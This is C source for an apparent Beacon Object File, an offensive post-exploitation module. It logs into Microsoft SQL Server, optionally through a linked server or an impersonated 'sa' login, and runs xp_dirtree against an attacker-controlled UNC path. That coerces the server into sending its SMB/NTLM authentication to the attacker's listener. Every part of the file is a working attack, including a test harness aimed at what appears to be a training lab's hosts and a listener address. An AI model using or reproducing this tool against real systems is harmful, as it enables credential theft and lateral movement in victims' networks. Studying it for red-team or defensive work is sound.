#include "bofdefs.h"
#include "base.c"
#include "sql.c"


void CoerceSmb(char* server, char* user, char* password, char* database, char* link, char* impersonate, char* listener, BOOL encrypt, char* driver)
{
    SQLHENV env		= NULL;
    SQLHSTMT stmt 	= NULL;
	SQLHDBC dbc 	= NULL;
	char * query	= NULL;
	SQLRETURN ret;
	size_t totalSize;


    if (link == NULL)
	{
		dbc = ConnectToSqlServer(&env, server, user, password, database, encrypt, driver);
	}
	else
	{
		dbc = ConnectToSqlServer(&env, server, user, password, NULL, encrypt, driver);
	}

    if (dbc == NULL) {
		goto END;
	}

	//
	// allocate statement handle
	//
	ret = ODBC32$SQLAllocHandle(SQL_HANDLE_STMT, dbc, &stmt);
	if (!SQL_SUCCEEDED(ret))
	{
		internal_printf("[!] Error allocating statement handle\n");
		goto END;
	}

	char* linkPrefix = "SELECT 1; ";
	char* prefix = "EXEC master..xp_dirtree '";
	char* suffix = "';";

	if (link == NULL)
	{
		internal_printf("[*] Triggering SMB request to %s on %s\n\n", listener, server);
		totalSize = MSVCRT$strlen(prefix) + MSVCRT$strlen(listener) + MSVCRT$strlen(suffix) + 1;
		query = (char*)intAlloc(totalSize * sizeof(char));
		MSVCRT$strcpy(query, prefix);
	}
	else
	{
		internal_printf("[*] Triggering SMB request to %s on %s via %s\n\n", listener, link, server);
		totalSize = MSVCRT$strlen(linkPrefix) + MSVCRT$strlen(prefix) + MSVCRT$strlen(listener) + MSVCRT$strlen(suffix) + 1;
		query = (char*)intAlloc(totalSize * sizeof(char));
		MSVCRT$strcpy(query, linkPrefix);
		MSVCRT$strncat(query, prefix, totalSize - MSVCRT$strlen(linkPrefix) - 1);
	}
	
	MSVCRT$strncat(query, listener, totalSize - MSVCRT$strlen(linkPrefix) - 1);
	MSVCRT$strncat(query, suffix, 	totalSize - MSVCRT$strlen(linkPrefix) - 1);

	//
	// Run the query
	//
	if (!HandleQuery(stmt, (SQLCHAR*)query, link, impersonate, TRUE)){
		goto END;
	}

	internal_printf("[*] SMB request triggered\n");

END:
	if (query != NULL) intFree(query);
	ODBC32$SQLCloseCursor(stmt);
	DisconnectSqlServer(env, dbc, stmt);
}


#ifdef BOF
VOID go( 
	IN PCHAR Buffer, 
	IN ULONG Length 
) 
{
	char* server;
	char* user;
	char* password;
	char* database;
	char* link;
	char* impersonate;
	char* listener;
	BOOL encrypt	= TRUE;
	char* driver 	= NULL;

	//
	// parse beacon args 
	//
	datap parser;
	BeaconDataParse(&parser, Buffer, Length);
	
	server	 	= BeaconDataExtract(&parser, NULL);
	user	 	= BeaconDataExtract(&parser, NULL);
	password 	= BeaconDataExtract(&parser, NULL);
	database 	= BeaconDataExtract(&parser, NULL);
	link 		= BeaconDataExtract(&parser, NULL);
	impersonate = BeaconDataExtract(&parser, NULL);
	listener 	= BeaconDataExtract(&parser, NULL);
	encrypt = BeaconDataInt(&parser) == 0;
	driver = BeaconDataExtract(&parser, NULL);

	server = *server == 0 ? "localhost" : server;
	user = *user == 0 ? NULL : user;
	password = *password == 0 ? NULL : password;
	database = *database == 0 ? "master" : database;
	link = *link  == 0 ? NULL : link;
	impersonate = *impersonate == 0 ?  NULL : impersonate;
	driver = (driver == NULL || *driver == 0) ? NULL : driver;
	
	if(!bofstart())
	{
		return;
	}

	if (UsingLinkAndImpersonate(link, impersonate))
	{
		return;
	}
	
	CoerceSmb(server, user, password, database, link, impersonate, listener, encrypt, driver);

	printoutput(TRUE);
};

#else

int main()
{
	internal_printf("============ BASE TEST ============\n\n");
	CoerceSmb("castelblack.north.sevenkingdoms.local", NULL, NULL, "master", NULL, NULL, "\\\\10.2.99.1", TRUE, NULL);

	internal_printf("\n\n============ IMPERSONATE TEST ============\n\n");
	CoerceSmb("castelblack.north.sevenkingdoms.local", NULL, NULL, "master", NULL, "sa", "\\\\10.2.99.1", TRUE, NULL);

	internal_printf("\n\n============ LINK TEST ============\n\n");
	CoerceSmb("castelblack.north.sevenkingdoms.local", NULL, NULL, "master", "BRAAVOS", NULL, "\\\\10.2.99.1", TRUE, NULL);
}

#endif
